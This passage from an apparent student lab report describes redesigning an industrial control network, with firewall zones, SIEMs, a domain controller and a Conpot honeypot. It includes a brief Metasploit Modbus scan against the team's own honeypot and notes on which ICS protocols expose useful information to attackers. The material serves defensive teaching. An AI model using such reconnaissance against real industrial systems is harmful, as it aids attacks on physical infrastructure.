Our brand-new design adopts industry security standards set by ISA/IEC 62443 while keeping the cost to profit ratio in mind.<br>
### 3.4.5.1	Secure by Design<br>
Since we got to redesign the network, we could implement new devices and routes to achieve maximum security with the lowest possible budget. The new zones are separated by firewalls and the SIEM system is monitoring everything. We also left clear spots open for security improvements in the future. We should always keep in mind that security is not a task to complete, but rather an ongoing process that needs to be maintained and improved on over time.<br>
### 3.4.5.2	Reduce Attack Surface<br>
We reduced the contact capability of devices (especially critical ones) to the outside network, thereby majorly decreasing the attack surface.<br>
### 3.4.5.3	Defense in Depth<br>
Our redesigned network has identified every asset and point of attack and improved its security either directly or indirectly. All devices are hardened and proper host-based solutions such as antivirus are installed.<br>
### 3.4.5.4	Essential Functions and Maturity Levels<br>
![Maturity Level Definitions](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/maturitylevel.png)<br>
_Figure 27 Maturity Level Definitions [3]_<br>

## 3.4.6	Our Final Improved Design<br>
![Final Improved Network Design with Security Levels](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/iacsnet_sl.png)<br>
_Figure 28 Final Improved Network Design with Security Levels_<br>

This is our new and improved design. We fixed all the issues and vulnerabilities found in our assessments and penetration test, and also added some new extra functionalities.<br>
For the details regarding the redesign and the workflow of the design, please refer to Section 3.7.<br>
 
# 3.5	COUNTERMEASURES<br>
Countermeasures are measures such as devices, tools, and procedures that mitigate vulnerabilities of the network system. We applied firewalls with rules that can block malicious traffic. We added SIEMs (Security Information and Event Management) to monitor and analyze the traffic, and a honeypot to lure hackers and understand attack patterns. Also, we added Windows Server 2019 Domain Controller to provide account administration and tools to manage the system.<br>
## 3.5.1	pfSense Firewall<br>
We used a FreeBSD based firewall called pfSense. It provides basic security functions such as intrusion prevention, firewall IP/Port filtering, and VPN and reporting features. Also, it is a stateful inspection firewall that inspects source IP address, destination IP address, ports, and sessions. For the incoming traffic, the default action is to block unless it matches the firewall policy. For the outgoing traffic, the default action is to allow unless it violates the firewall policy.<br>
We set up two firewalls to monitor network traffic and decide whether to allow or block certain traffic. The first firewall isolates the IDMZ and Industrial Zone. This firewall blocks incoming traffic to the Industrial Zone and allows outgoing traffic on some ports to the IDMZ. Also, we set a policy to block the connection between Industrial Zone and Enterprise Zone or WAN network. The second firewall isolates the public network and IT business network. The IT business network can access the WAN via some ports, but the public network cannot access the IT business network.<br>
## 3.5.2	Security Information and Event Management (SIEM)<br>
### 3.5.2.1	Security Onion SIEM<br>
Security Onion is a solution that provides IDS (Intrusion Detection System) including NIDS (Network Based Intrusion Detection System) and HIDS (Host Based Intrusion Detection System), security monitoring, and log management. It provides strong indexing and searching features, visualization, and analysis tools. Security Onion includes Elasticsearch, Logstash, and Kibana. First, Logstash collects logs and Elasticsearch attaches indexes to the logs. Next, Kibana analyzes and visualizes the traffic from the SOC (Security Operations Center). Also, Security Onion has lots of other tools and solutions. For example, there are tools derived from OSSEC such as HIDS (Wazuh HIDS).<br>
We placed Security Onion in the IDMZ and assigned 4 NICs. We assigned IP address to one of the NICs, which enables us to view the Security Onion Dashboard. The other 3 NICs work as sniffing interfaces by creating connections to IDMZ, and OT and IT networks.<br>
### 3.5.2.2	Splunk SIEM<br>
Splunk is a machine learning data platform that collects, analyzes, and visualizes data with no limits in real time. Machine data covers server and network logs, installation data, application logs, and all other data in any format. Splunk has almost no limit because it allows any format and size of data. Also, it provides an end-to-end solution because it can cover data generation to data analysis and technical reporting with visualization features.<br>
We assigned Splunk as the second SIEM to monitor traffic from our honeypot. It interacts with the honeypot and sorts out the logs based on the protocols. We can customize the alerts and the following features after the traffic detection. For example, if there is an HTTP GET request, an alert is triggered and Splunk creates reports and sends emails to the administrator in real time.<br>
## 3.5.3	Windows Server 2019 Domain Controller<br>
Windows Server 2019 has lots of features such as SDN (software-defined networking), which enables virtual network peering, encryption, and inspection. For our system, we set Windows Server 2019 as a domain controller and mainly used account administration and system management control features. We set this domain controller to control domain user accounts for each workstation based on their security groups. Security groups determine the permissions for each personnel and block unauthorized access. Also, the domain controller works as a DNS server for the entire plant.<br>
 
# 3.6	HONEYPOT<br>
A honeypot is a replication of the target systems to detect abnormal access by pretending to have sensitive information without any disruption to the real assets. It helps to increase security awareness, collect data, and provide attacker behavior and attack patterns to analyze. Honeypots should be easily exposed to hackers and look vulnerable and easily hackable [11].<br>
## 3.6.1	Honeypot Selection<br>
### 3.6.1.1	Purpose of Honeypots<br>
The purpose of honeypots can be divided into two main categories. The first purpose is to lure hackers to obtain or capture information. In this case, it must be able to faithfully perform the functions of collecting information and controlling the system. The second purpose is to evade an attack. It plays the role of a spoof server to protect important systems. A honeypot should be easily exposed to hackers and appear vulnerable as if it could be easily hacked. Also, it should monitor packets that are passing through the system and provide logs of the packets [11].<br>
### 3.6.1.2	Difference Between Low Interaction and High Interaction Honeypot<br>
To choose an appropriate honeypot for the network architecture, we need to consider the deployment and sophistication of the network. Honeypots can be divided into low interaction and high interaction. Low interaction honeypots give a limited access to the OS and emulate a small amount of internet protocols and network services. On the other hand, high interaction honeypots provide root shell access to attackers and make it easy to spot threats and track an attacker’s behavior [11]. There are lots of tools to escalate privileges or alert of lateral movements to attack sensitive data in high interaction honeypots. However, the downside to a high interaction honeypot is that it takes a longer time to build and requires more RAM.<br>
Our project is a simple network which should be done in five weeks, so we chose a low interaction honeypot which is a light version. Also, due to COVID-19, we must use personal computers and virtual environment, which creates limitations regarding storage and performance. So, we chose to use a low interaction honeypot and applied extra features to it [12].<br>
## 3.6.2	Configuring the Honeypot<br>
We chose the pre-built low interaction honeypot named Conpot, which is easy to deploy, modify, and expand. It supports protocols like Modbus TCP, SNMP, and HTTP. Also, it acts as a proxy to capture interactions and traffic with emulated PLCs (Programmable Logic Controllers). Conpot can be optionally configured to report back attack data to provide real attack patterns to researchers. It is a community-supported honeypot that provides supportability to maintain in the future [5].<br>
### 3.6.2.1	Placement of Honeypot<br>
Our network consists of three zones (Enterprise, IDMZ, and Industrial) and a WAN. The IDMZ contains tools and interfaces used to monitor and manage network. We installed the honeypot in the IDMZ to collect data from both LANs. We can receive an early alert when an unauthorized user tries to enter the security domain if we place the honeypot in the IDMZ. Also, we can prevent exposing our internal network to hackers.<br>
### 3.6.2.2	Installation and Configuration of the Host OS<br>
We chose Kubuntu 20.04 LTS as the host OS because it is a lightweight OS, and the deployment is simple and light. Kubuntu is designed in the KME environment and it is much faster and easier to run compared to Ubuntu, which is based in GNOME [13].<br>
We used a standard installation procedure to install Kubuntu in VMware. We assigned 2GB RAM, maximum 20GB hard disk, and a NAT network adapter. We used a NAT network adapter for now because we need an internet connection to install Conpot and update the operating system. After the tool installation, we will change the adapter to an IDMZ Host only network adapter and assign 10.10.20.25 as the IP address [13].<br>
### 3.6.2.3	Conpot Installation<br>
There are two ways to install Conpot: Virtualenv or Docker. Virtualenv is a general way to keep Python installations using the pip command. Docker provides a quick installation by building a docker image from source. We tried to install with Docker, but it generated log issues and did not create a conpot.log file. To fix this problem, we chose to install Conpot with Virtualenv.<br>
### 3.6.2.4	Installation on Host Using Virtualenv<br>
Installation of Dependencies<br>
Before the Conpot installation, we need to check the dependencies. Conpot uses python 3.6 and we can check if the system uses that version via the “python –version” command. Then, we need to install other dependencies such as libevent-dev. Conpot’s document website suggests following command [5]:<br>
```
$ sudo apt-get install git libsmi2ldbl smistrip libxslt1-dev python3.6-dev libevent-dev default-libmysqlclient-dev
```
<br>Creation of Virtualenv and Activation of the Environment<br>
After the installation of all the dependencies, the virtualenv command was used to create an isolated Python environment. Virtualenv contains Python libraries by itself and it causes less disruption during configuration by minimizing version control errors.<br>
```
$ virtualenv --python=python3.6 conpot
```
<br>Then, activate the created environment.<br>
```
$ source conpot/bin/activate
```
<br>Upgrade Basic Tools and Install Conpot from PyPI<br>
```
$ pip3 install --upgrade pip
$ pip3 install --upgrade setuptools
$ pip3 install cffi
$ pip3 install conpot
```
<br>After the Conpot installation, run the “conpot -f -d default” command to start Conpot.
This following screenshot shows that Conpot is started and running. We can see that the FTP, HTTP, IPMI, Modbus, S7Comm, SNMP, and TFTP servers started.<br>
![Conpot Up and Running](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/logs.png)<br>
_Figure 29 Conpot Up and Running_<br>

### 3.6.2.5	Default Protocols in Conpot<br>
**Modbus**<br>
Modbus is a master/slave-based protocol which is designed to ensure communication between PLCs. It is a standard communication protocol that controls devices and allows monitoring features. The Modbus protocol can be an indication of a SCADA device for an attacker. When attackers notice that the target system is using Modbus, they can understand that this system is using devices like PLCs.
**SNMP**<br>
SNMP (Simple Network Management Protocol) is a protocol that monitors and controls devices on a network to share information. Hackers can analyze SNMP to attack databases for information on hosts, such as user groups and account information, software installed and ports that are open. The list of software can be an attack point, because it helps attackers to determine the version of the software [14].
**HTTP**<br>
HTTP (Hyper Text Transfer Protocol) allows communication between web browsers and servers. Hackers can obtain critical information like usernames and passwords by sniffing HTTP headers. Also, HTTP provides HMI (Human Machine Interface) information to the attackers.<br>
## 3.6.3	Conpot Simulation<br>
### 3.6.3.1	Nmap<br>
By running an Nmap command, we can see the ports that are open which can be easy targets for attackers.<br>
![Nmap Scan of Conpot Honeypot](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/ports.png)<br>
_Figure 30 Nmap Scan of Conpot Honeypot_<br>

For example, FTP statistics for the client are detected in Conpot.<br>
![Conpot FTP Statistics](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/stats.png)<br>
_Figure 31 Conpot FTP Statistics_<br>

### 3.6.3.2	Exploitation of Modbus Protocol<br>
Next, we will assume that an attacker is trying to exploit the Modbus protocol.<br>
![Using Metasploit to Search for Modbus Attacks](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/modbus_attack.png)<br>
_Figure 32 Using Metasploit to Search for Modbus Attacks_<br>

We can see a list of tools that use the Modbus protocol. For example, we will exploit using the auxiliary/scanner/scada/modbus_findunitid module, which enumerates Modbus unit ID and station ID.<br>
![Running an Exploit on the Modbus System](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/modbusexploit.png)<br>
_Figure 33 Running an Exploit on the Modbus System_<br>

We are using a NAT adapter for now and the result of Modbus exploit says the slave does not exist. However, after we assign an appropriate IDMZ IP address, we expect to see the connection of the Modbus TCP protocol.<br>
![Modbus Exploit: Client Does Not Exist Error](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/modbuslogs.png)<br>
_Figure 34 Modbus Exploit: Client Does Not Exist Error_<br>

## 3.6.4	Monitoring on the Honeypot Results<br>
### 3.6.4.1	Log Analysis<br>
If the attacker runs commands like Nmap and uses Metasploit exploits, Conpot automatically generates a log file named conpot.log. To analyze the log files, we used Splunk, which is optimized for log data generated by computers and network devices. Splunk is a large capacity log collection and analysis system that collects logs and extracts the results desired by users. It sorts out the logs using indexes, and generates reports, charts, and alerts. We used Designing and Implementing a Honeypot for a SCADA Network as a reference to connect Conpot and Splunk [15].<br>
### 3.6.4.2	Splunk Installation<br>
**Splunk Platform Selection**<br>
There are four versions of Splunk platform products. Splunk Enterprise provides all the solutions and tools of Splunk. Splunk Light is a lighter version and provides less tools, and Splunk Free is a free version which has minimal tools like index. Splunk Cloud is a version that operates without deploying infrastructure. We chose Splunk Enterprise because it provides a 60day trial and provides various ways to analyze log files and create alerts [16].<br>
**Splunk Installation**<br>
We first downloaded Splunk Enterprise from the Splunk website and started the installer using “sudo ./splunk start”. After the installation, we added a new index for the log files from Conpot. Then, we connected the localhost database to the Splunk database.<br>
![Creating a Custom Index for Conpot in Splunk](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/splunk.png)<br>
Figure 35 Creating a Custom Index for Conpot in Splunk<br>
Now, all the logs generated in the conpot.log file are connected to Splunk and sorted by date and index.<br>
## 3.6.5	Alerting on the Honeypot Results<br>
### 3.6.5.1	Real-Time Alert Creation<br>
We added three real-time alerts to main protocols and assigned the “conpot” index that we created in the prior step. Also, we assigned appropriate search fields to each protocol. For example, we assigned “HTTP GET request” to sort out HTTP alerts.<br>

_Table 1 Alert Triggers_<br>

| Protocol | Alert | Email - Severity | Triggered - Alert Severity | Search |
| --------------- | --------------- | --------------- | --------------- | --------------- |
| Modbus | Conpot Modbus Traffic | Highest | Critical | Index=“conpot” “Modbus traffic from” |
| HTTP | Conpot HTTP GET Request | High | High | Index=“conpot” “HTTP GET request” |
| SNMP | Conpot SNMP Session | Normal | Normal | Index=“conpot” “SNMP session from” |
| FTP | Conpot FTP traffic | Low | Low | Index=“conpot” “FTP” |

When an unauthorized access alert is triggered, administrators should see it immediately to prevent malicious attacks. We added an email feature to send the details of the attack to the administrator. Also, we added a feature to list triggered alerts and assigned severity to each alert. The severity of Modbus is set to critical because it is unlikely that a system would randomly generate the Modbus service.<br>
3.6.5.2	Splunk Simulation<br>
As a test, we set an alert for the FTP protocol and ran Nmap. In Splunk, FTP alerts are triggered and sorted out in the Triggered Alerts list.<br>
![Splunk Dashboard Showing Triggered Alerts](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/splunkalerts.png)<br>
_Figure 36 Splunk Dashboard Showing Triggered Alerts_<br>

Also, triggered alerts are immediately sent to the administrator’s email. This helps the administrator to notice alerts based on the pre-set protocols.<br>
![Splunk Alert Email Test](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/email.png)<br>
_Figure 37 Splunk Alert Email Test_<br>
 
# 3.7	IMPROVED NETWORK DESIGN<br>
Our improved IACS (Industrial Automated Control System) network design (Figure 38) was built on the original we made, with a focus on separating equipment by establishing zones. Compared to the original network (Figure 4), we introduced an IDMZ (Industrial Demilitarized Zone) and a Bridge Network, and no longer rely on the Engineering Workstation to separate the IT and OT networks. By creating these extra zones, and using firewalls, we were able to restrict unnecessary communication between devices. This design element by itself dramatically increased our plant network security.<br>
 
Figure 38 Improved Network Design<br>
## 3.7.1	Multiple Firewalls<br>
One of the major benefits of this model that has two firewall appliances is that we could start to create custom rule sets that govern the flow of data in our network. For example, in the design depicted above (Figure 38), the IDMZ firewall was configured to block all network traffic from entering the Industrial Zone, while still allowing systems in the Industrial Zone to reach out (on specific ports) to the IDMZ. Devices such as the Engineering Workstation were then still able to be part of the plant domain controlled by the Windows Server machine in the IDMZ. Updates and monitoring statistics could also be sent by devices in the Industrial Zone to the IDMZ for processing.<br>
In this model, we completely blocked any direct communication between the Industrial Zone and the Enterprise Zone. Industrial Zone devices were also blocked from accessing the Internet via the WAN network.<br>
The pfSense firewalls we used are stateful firewalls, meaning that if a device is permitted to send traffic one way through the network, the firewall will automatically permit the matching response traffic back in [17]. The firewall does this by use of a state table, which is a record of all currently active connections, and uses it to match potential response traffic. This mechanism meant that our rule sets only had to focus on where the traffic was originating – say from the OT Network – and then we could define what traffic was allowed to leave that network. Communication that did not correlate with an initiated OT Network request was then blocked by default.<br>
### 3.7.1.1	IDMZ-FW Rules Summary<br>
As mentioned above, most of the traffic from our OT Network / Industrial Zone was blocked from going to any other zone. The exception to this was that we wanted to permit certain types of traffic that were necessary for IACS plant operation.<br>
We created several rules that enabled devices in our OT Network / Industrial Zone to access both the Domain Controller and the Security Onion systems via specific ports (related to traffic type). For example, the Wazuh HIDS (host-based intrusion detection system) that reported back to Security Onion required TCP/UDP port 514 for its agent connection, TCP port 55000 for the API, and TCP port 1515 for its registration service. Similarly, Microsoft’s AD DS (Active Directory Domain Services) required port 88 for Kerberos authentication, 445 for SMB shares, and several other ports for various domain services (see Appendix – Configuration Document for more details).<br>
Notably, it was not required to have these ports open both ways – meaning our rules could deny any connections initiated by the IDMZ without impacting required functionality. We also allowed our Industrial Zone devices to test connectivity via ICMP (Internet Control Message Protocol) echo requests to the IDMZ and the local default gateway.<br>
For devices that resided inside the IDMZ, we allowed more communication capabilities. Our domain controller for instance was allowed to access the public internet to lookup DNS (Domain Name System) requests as it was configured to be the DNS server for our network. We also permitted ports 80 (HTTP) and 443 (HTTPS) for web access, port 123 for NTP (Network Time Protocol) time syncing, and port 587 for our honeypot to send email alerts. Finally, ICMP pings were permitted to anywhere but the Industrial Zone.<br>
### 3.7.1.2	GW-FW Rules Summary<br>
Our gateway firewall (connecting WAN, Enterprise, and Bridge Net zones) focused on rules that govern the IT Network / Enterprise Zone. We allowed these devices access to the Domain Controller and Security Onion systems via the same port allowances described in the Industrial Zone section above. Enterprise Zone devices were also allowed to access the web via ports 80 and 443, get time updates via NTP port 123, and ping using ICMP echo requests to anywhere but the Industrial Zone.<br>
## 3.7.2	The Industrial Zone<br>
Since the Industrial Zone had direct control over physical process equipment, we decided to lock it down. We moved the Engineering Workstation to this zone and eliminated its direct tie to the Enterprise Zone (IT Network). The workstation was also upgraded to Windows 10 and had its host-based Windows Firewall enabled. It was still able to perform its duties to monitor and reprogram the control equipment (Modbus TCP Server), as well as authenticate against the Domain Controller in the IDMZ. This was done by opening only the required ports on the pfSense firewall for Microsoft’s AD DS in the direction of the Industrial Zone to the IDMZ.<br>
Our Modbus TCP Server still ran on the same Kubuntu Linux host machine but was now in a much more secure LAN (Local Area Network).<br>
## 3.7.3	The IDMZ (Industrial Demilitarized Zone)<br>
Building up from the Industrial Zone, we moved on to our primary addition to the IACS network design – the IDMZ. The IDMZ acted as a barrier between the Enterprise and Industrial zones, as traffic from either of these two zones could communicate with the IDMZ, but not directly with one another. As mentioned earlier, there were also other restrictions placed on the IDMZ; chiefly that it could not initiate a connection with the Industrial Zone – it was only able to respond to queries that originated from the Industrial Zone.<br>
This zone also got a SOC (Security Operations Center) monitoring workstation, which was connected to the Security Onion and honeypot reporting Dashboards. The purpose of the machine was to give the security personnel access to view what was going on in the network and to allow them to be able to respond when alerts were triggered. We cover more on Security Onion, the Domain Controller, and the honeypot we chose in Section 3.8 (Additional Security Appliances).<br>
## 3.7.4	The Bridge Network<br>
The Bridge Network in this design was exclusively for our two pfSense firewalls to communicate with one another. By adding this small network, we could be assured that traffic passing through the zone had already been filtered by one of the firewalls. It was somewhat of a trusted area; however, we would not advise running any operating equipment here.<br>
One adjustment we would make to the network layout if we had more time would be to add another small network for firewall administration. This network would consist of administration workstations only, and the firewalls would be configured so their web accessible control panels were only available on this subnet. Doing this would reduce the attack surface of the network by removing the potential for an attacker to break into the firewall configuration interface from any other LAN, as shown in our penetration test.<br>
## 3.7.5	The Enterprise Zone<br>
In our improved design, the Enterprise Zone was largely the same, consisting of one Business Workstation, with some modifications and network restrictions in place. This workstation was also upgraded to Windows 10 Enterprise and had its Windows Firewall and Automatic Updates enabled. We joined the machine to our plant domain and configured it with a standard (non-administrator) domain user account.<br>
## 3.7.6	The WAN<br>
The WAN, or Public Network as it was called previously, remained as it was in the initial design. This was because while we were able to make changes to the internal workings and design of our IACS network, we realistically had no control over the public internet. We had to assume there would be bad actors on this network segment and adjusted our inside network as much as we could to combat / monitor for potential breaches. The following section goes into additional countermeasures we installed in our network to improve both security and traffic visibility.<br>
# 3.8	ADDITIONAL SECURITY APPLIANCES<br>
To improve the network visibility and help guard against attacks, we set up a few additional security appliances in our IDMZ.<br>
## 3.8.1	Windows Server 2019 Domain Controller<br>
While perhaps not technically considered a security appliance, a Domain Controller does help bolster the security of the network by offering many account administration and system management controls. We chose to set up a Windows Server 2019 based Domain Controller and created a custom local domain for our plant workstations to sign onto. Windows Server 2019 was chosen because it was a fairly recent release that was receiving security updates and patches from Microsoft, and it was a stable platform that could grow with our network needs.<br>
By adding a domain, we were able to control the Windows 10 based workstations in our plant via Group Policies and domain user accounts. What this meant was that the workstations no longer had a single administrator logon account that was tied to that particular workstation, but rather personnel in the plant each had their own domain account they used to logon to a workstation. These accounts were then assigned to security groups for which we assigned different permissions based on job roles and requirements.<br>
The Domain Controller in our network also served as the DNS (Domain Name System) resolver for the entire IACS plant. This allowed us to more easily monitor all DNS requests associated with website name resolutions and other services that required DNS lookups. It also meant that we could manually add DNS mappings for our local network.<br>
## 3.8.2	Security Onion SIEM (Security Information and Event Management)<br>
As stated on the about page of its documentation, “Security Onion is a free and open Linux distribution for threat hunting, enterprise security monitoring, and log management” [4]. We chose the platform as it runs a variety of tools which allowed us to collect information about our network and the traffic being sent on it. Security Onion has a web accessible Dashboard (powered by Kibana) that can show network traffic trends and help visualize network activity. It also has the capability to detect potential threats to the network and generate alerts based on traffic patterns and signatures (Suricata) [4].<br>
We set up Security Onion with 4 NICs (Network Interface Cards). The first of these resided on the IDMZ network and was the management interface. This NIC had the 10.10.20.253 address associated with it and was how we connected to and viewed the reporting dashboards Security Onion offers. The other 3 NICs did not have IP addresses, and were connected one each to the IDMZ, OT Network and IT Network. These were sniffing connections for traffic monitoring and therefore did not require IP addresses as their sole purpose was to collect a copy of the traffic sent on each network.
Security Onion also supports Wazuh security monitoring as a HIDS (host-based intrusion detection system) that is installable on client machines [18]. We configured our Windows based server and workstation computers as well as our Linux based honeypot and Modbus server with Wazuh Agents, which all sent event and security monitoring logs to Security Onion. Security Onion was then able to parse and process the logs and present information and alerts based on this data.<br>
Osquery is another package supported by Security Onion that we installed on our client machines. Osquery enabled us to request real-time information and reporting from our network systems via SQL-esque search commands in the Kolide Fleet dashboard [19]. This type of information can be helpful for troubleshooting systems, ensuring all devices are up to date, and more.<br>
## 3.8.3	Conpot Honeypot<br>
A honeypot is a system that lures an attacker by mimicking valuable devices or services on the network. When interacted with by an attacker, the honeypot can provide useful information to the security team, such as alerting them to the attack and providing insights into what kind of attack is being launched (e.g., brute forcing passwords, uploading malware, etc.) [20].<br>
The honeypot we chose to use for our network was Conpot, which is an ICS tailored honeypot that can serve as a decoy control system environment. It does this by running servers for Modbus, S7Comm, SNMP (Simple Network Management Protocol), FTP (File Transfer Protocol), and other common industrial protocols [5]. We set up our honeypot in the IDMZ and enabled log reporting and visualizations through the Splunk SIEM Dashboard, which was viewable from the SOC Workstation (Mon-Wkstn).<br>
Some of the other benefits of using the Conpot honeypot were that it was not demanding resource wise (requires minimal RAM and CPU allocation), and that it could be run as a Python script [5]. Because of this, we decided to run a Kubuntu Linux virtual machine as the platform for the honeypot. We then installed Conpot using a Python virtual environment (Conpot required Python version 3.6 to run properly) and set up Splunk so it was able to access the Conpot log file.<br>
 
# 3.9	FINAL NETWORK ASSESSMENT<br>
Based on ISA/IEC 62443, the next logical section is to repeat the past steps for the new design to ensure all the vulnerabilities found are remedied or mitigated. But due to the shortage of time and the size of this project, this never happened. Either way, we can explain what our typical workflow would have been and what the plan is moving forward.<br>
## 3.9.1	Final Assessment Workflow<br>
![Final Assessment Workflow Diagram](https://github.com/d0ntblink/ICS_Vuln_LAB/blob/master/Pictures/post_assessment.png)<br>
_Figure 39 Final Assessment Workflow Diagram_<br>

The workflow starts right after designing the new network and implementing it. Its main purpose is to measure the effectiveness of the implemented security controls and compare them to the tolerable risk for their specific zones or conduits.<br>
### 3.9.1.1	Residual Risk<br>
Residual risk includes vulnerabilities that remain even after all planned risk remediation and efforts are implemented. Even with an astute vulnerability sanitation program, there will always be small relics of risks that remain.<br>
Management is responsible for developing and communicating the risk tolerance of the organization and the level of risk the organization is willing to accept – which allows the information security manager to determine the level of risk mitigation that should be taken to reduce residual risk to acceptable levels [1].<br>
### 3.9.1.2	Redo and Redesign<br>
If the residual risk is greater than the determined tolerance for a specific zone or conduit, the security for that zone needs to be rethought and redesigned. Then, the same workflow and process is repeated to test the new security controls and assess them.<br>
## 3.9.2	Moving Forward<br>
Every smart and modern organization understands that security is not a set of check lists that you could just tick off and deem as done. Cyber threats are evolving day by day, so the security needs to evolve with them, or even attempt to stay ahead of them.<br>
### 3.9.2.1	Building a Sanitary Security Hygiene<br>
Periodic security assessments need to be scheduled and carried out thoroughly and carefully. Management has to invest in a good security training program for the employees and periodically challenge their knowledge.<br>
### 3.9.2.2	Physical Security<br>
As this was mostly a cybersecurity report and not a full information security report, we did not provide any information about the physical security of the organization. But based on ISA/IEC 62443, physical security should be also assessed periodically and updated/upgraded often. None of our protective IT solutions – like firewalls – can stop an attacker from physically connecting to a switch or OT device if they can access them in the field. Critical devices should be kept in locked boxes with 24/7 security that monitors whoever accesses them and when this access occurs.<br>
